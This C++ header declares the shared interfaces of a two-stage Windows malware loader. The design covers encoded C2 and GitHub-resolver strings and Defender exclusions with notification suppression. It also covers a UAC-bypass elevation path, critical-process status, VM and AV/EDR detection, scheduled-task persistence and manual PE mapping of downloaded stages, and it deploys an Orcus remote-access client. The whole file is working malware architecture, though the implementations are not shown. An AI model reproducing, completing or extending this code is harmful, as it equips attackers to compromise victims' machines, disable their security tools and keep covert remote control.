#pragma once
#include "rbh_common.h"

// Shared declarations for the two-stage chain. Encoded string blobs are
// declared with explicit sizes; definitions in encoded_strings.cpp must
// match exactly. tools/set_strings.ps1 preserves byte counts per blob and
// roundtrip-verifies each rewrite, so these stay stable.

// Stage blob magic: first four bytes of every stage1/stage2 bin.
#define RBH_STAGE_MAGIC { 'O', 'L', 'L', '2' }

// Shared runtime config — defined in process.cpp.
struct Config {
    WCHAR volumeSerial[16];
    WCHAR systemDrive[4];
    bool criticalEnabled;
    bool isElevated;
};

extern Config g_cfg;

// StageContext and Manifest are defined in rbh_common.h — the single source
// of truth for the cross-stage context layout.

// ---------------------------------------------------------------------------
// Encoded strings — sizes are authoritative, definitions must match.
// ---------------------------------------------------------------------------

// Bootstrap/config strings (refreshed by each daily rotation).
// Widths sized for real hosts: base = "http://" + IPv4 + ":" + port + slack;
// key = the longest campaign key the settings form accepts.
extern const BYTE kVpsBaseFallback[96];
extern const BYTE kPullKeyFallback[160];
extern const BYTE kLaunchTokenFallback[28];

// Launch gate.
extern const BYTE kRunTokenArg[20];       // --rbh-run=
extern const BYTE kRunTokenEnv[26];       // RBH_RUN_TOKEN
extern const BYTE kElevAttemptEnv[32];    // RBH_ELEV_ATTEMPT

// GitHub resolver.
extern const BYTE kGithubHost[28];
extern const BYTE kGithubPath[110];
extern const BYTE kGithubPat[80];
extern const BYTE kGithubUserAgent[82];
extern const BYTE kGithubAccept[62];
extern const BYTE kGithubApiVersion[20];
extern const BYTE kBearerFormat[48];
extern const BYTE kUserAgentHeaderFormat[28];
extern const BYTE kAcceptHeaderFormat[20];
extern const BYTE kKeyHeaderFormat[26];

// Manifest keys (not decoded — parser uses raw ASCII prefixes).
// Kept as blobs for rotation; the parser is plain-C ASCII, so these are
// placeholders for future use.
extern const BYTE kManifestPath[24];
extern const BYTE kBuildKey[12];
extern const BYTE kLaunchKey[14];
extern const BYTE kStage1Key[14];
extern const BYTE kStage2Key[14];
extern const BYTE kHostKey[10];
extern const BYTE kDllKey[8];
extern const BYTE kBaseDirPrefix[10];

// System32 artifact names.
extern const BYTE kGuardianName[42];
extern const BYTE kPayloadName[42];
extern const BYTE kOrcusClientName[32];
// WSC stand-down host: the DLL dropped next to it and the process it rides.
extern const BYTE kWscDllName[26];
extern const BYTE kWscHostExe[22];
extern const BYTE kTmpSuffix[8];
extern const BYTE kSystemDriveEnv[22];

// Defender registry keys / values.
extern const BYTE kDefenderExclusionKey[104];
extern const BYTE kGpDefenderExclusionKey[122];
extern const BYTE kDefenderUxKey[104];
extern const BYTE kGpDefenderUxKey[122];
extern const BYTE kNotificationSuppress[42];
extern const BYTE kScNotificationsKey[148];
extern const BYTE kScDisableNotifications[40];
extern const BYTE kSecHealthUiExe[30];
extern const BYTE kUserenvDll[22];
extern const BYTE kRefreshPolicyEx[30];
extern const BYTE kPushNotifKey[136];
extern const BYTE kNoToastValue[60];
extern const BYTE kToastSettingsKey[214];
extern const BYTE kEnabledValue[14];
extern const BYTE kSystemSettingsAdminFlows[58];
extern const BYTE kCleanmgrAdminHelper[40];
extern const BYTE kRunasVerb[12];
extern const BYTE kActiveExe[22];
extern const BYTE kPathEnv[10];
extern const BYTE kNtdllName[18];
extern const BYTE kRtlAdjustPrivilege[36];
extern const BYTE kNtSetInformationProcess[46];

// Guardian / payload exports and heartbeat.
extern const BYTE kHostStartExport[18];
extern const BYTE kHostHeartbeatExport[26];
extern const BYTE kHeartbeatPrefix[34];
extern const BYTE kGuardGlobalPrefix[44];
extern const BYTE kGuardLocalPrefix[42];
extern const BYTE kReadyGlobalPrefix[34];
extern const BYTE kReadyLocalPrefix[32];

// Scheduled task identity.
extern const BYTE kOrcusTaskName[38];
extern const BYTE kTaskName[28];
extern const BYTE kOldTaskName[34];
extern const BYTE kTaskAuthor[34];
extern const BYTE kTaskDescription[46];

// VM check blobs.
extern const BYTE kVmSkipFlag[16];
extern const BYTE kVmDiskEnumPath[152];
extern const BYTE kVmBiosKey[64];
extern const BYTE kVmSysMan[36];
extern const BYTE kVmSysProduct[34];
extern const BYTE kVmBiosVendor[20];
extern const BYTE kVmSubVmware[12];
extern const BYTE kVmSubVBox[8];
extern const BYTE kVmSubQemu[8];
extern const BYTE kVmSubInnotek[30];
extern const BYTE kVmSubVirtualBox[20];
extern const BYTE kVmSubKvm[6];
extern const BYTE kVmProc1[24];
extern const BYTE kVmProc2[30];
extern const BYTE kVmProc3[24];
extern const BYTE kVmProc4[22];
extern const BYTE kVmProc5[26];
extern const BYTE kVmDir1[38];
extern const BYTE kVmDir2[66];
extern const BYTE kVmDir3[14];
extern const BYTE kVmDiskVmware[12];

// Security-product process names (wide, NUL-separated), decoded at use time.
extern const BYTE kAvProcessNames[794];
extern const BYTE kVmDiskVBox[8];
extern const BYTE kVmDiskQemu[8];
extern const BYTE kVmDiskDisk[14];

// ---------------------------------------------------------------------------
// Cross-module functions
// ---------------------------------------------------------------------------

// process.cpp
bool SetProcessCritical(bool enabled);
void InitProcessShims();
void WINAPI ExitProcessShim(UINT exitCode);
FARPROC WINAPI GetProcAddressShim(HMODULE module, LPCSTR name);

// cfg_thunk.cpp — indirect calls into manually mapped images must not be
// CFG-instrumented; a mapped image has no entry in the process CFG bitmap and
// a guarded call to it raises __fastfail. See cfg_thunk.cpp.
extern "C" {
void* RbhCallEntryNoArgs(void* entry);
void* RbhCallEntryDllMain(void* entry, void* module, unsigned long reason, void* reserved);
void RbhCallTlsCallback(void* callback, void* module, unsigned long reason, void* reserved);
}

// session.cpp
bool IsSessionEnding();
bool BeginSessionGuard();
void EndSessionGuard();
DWORD SessionWaitForSingleObject(HANDLE handle, DWORD timeout);
void SessionSleep(DWORD milliseconds);
void SessionYield();

// defender.cpp
void ConfigureDefender();
bool SetOrcusExclusions(const WCHAR* clientPath, const WCHAR* clientName);
bool ExclusionVerified();
bool SetRegExclusion(const WCHAR* keyPath, const WCHAR* path);

// elevate.cpp
bool TryPrivilegedLaunch();
bool PlantFromMemory(const BYTE* pe, SIZE_T cb, const WCHAR* volume);
bool RemoveElevationPlant();
HANDLE CreateElevationReadyEvent();
void SignalElevationReady();

// gate.cpp — launch authorization for the delivery hop.
bool ParseRunToken(WCHAR* out, size_t cch);
bool LaunchAuthorized(const WCHAR* token, const Manifest& manifest, bool requireTempPath);
bool IsElevatedReEntry();

// network.cpp
bool HttpGet(const WCHAR* url, const WCHAR* key,
             std::vector<BYTE>& out, SIZE_T maxBytes);
bool HttpPost(const WCHAR* url, const WCHAR* key,
              const std::vector<BYTE>& body, SIZE_T maxResponseBytes);
bool HttpGetGithubConfig(WCHAR* base, size_t baseCch,
                         WCHAR* key, size_t keyCch,
                         BYTE* tlsPinOut, BOOL* hasTlsPin);
bool HttpGetManifest(const WCHAR* baseUrl, const WCHAR* key, Manifest& out);
bool BuildManifestUrl(const WCHAR* baseUrl, WCHAR* out, size_t cch);

// pe_check.cpp
bool ValidatePe64(const BYTE* data, SIZE_T size, bool requireDll);
bool ValidatePeImage(const BYTE* data, SIZE_T size);
bool ValidateStageHeader(const BYTE* data, SIZE_T size);
bool MapShellcode(const BYTE* data, SIZE_T size, void** outBase);

// pe_map.cpp — full PE mapping (sections + relocs + imports + TLS).
// Stage EXEs are real PEs and MUST be mapped with this, not MapShellcode.
bool MapAndRunStage(const std::vector<BYTE>& pe, StageContext* ctx,
                    HANDLE* outThread, BYTE** outBase);
StageContext* TakeStageHandoff();

// persistence.cpp
bool CreateGuardianTask(const WCHAR* guardianPath);
bool CreateOrcusTask(const WCHAR* clientPath);
bool LaunchOrcusClient(const WCHAR* clientPath);
bool LaunchGuardian(const WCHAR* guardianPath, HANDLE* readyEvent);
HANDLE CreateReadyEvent();

// vm_check.cpp
bool VmDetected();

// av_check.cpp - true when a non-Defender AV/EDR process is present.
bool AvPresent();

// Constants shared with the stage/guardian modules.
#define MAX_PATH_LEN 1024
#define READY_WAIT_MS 30000
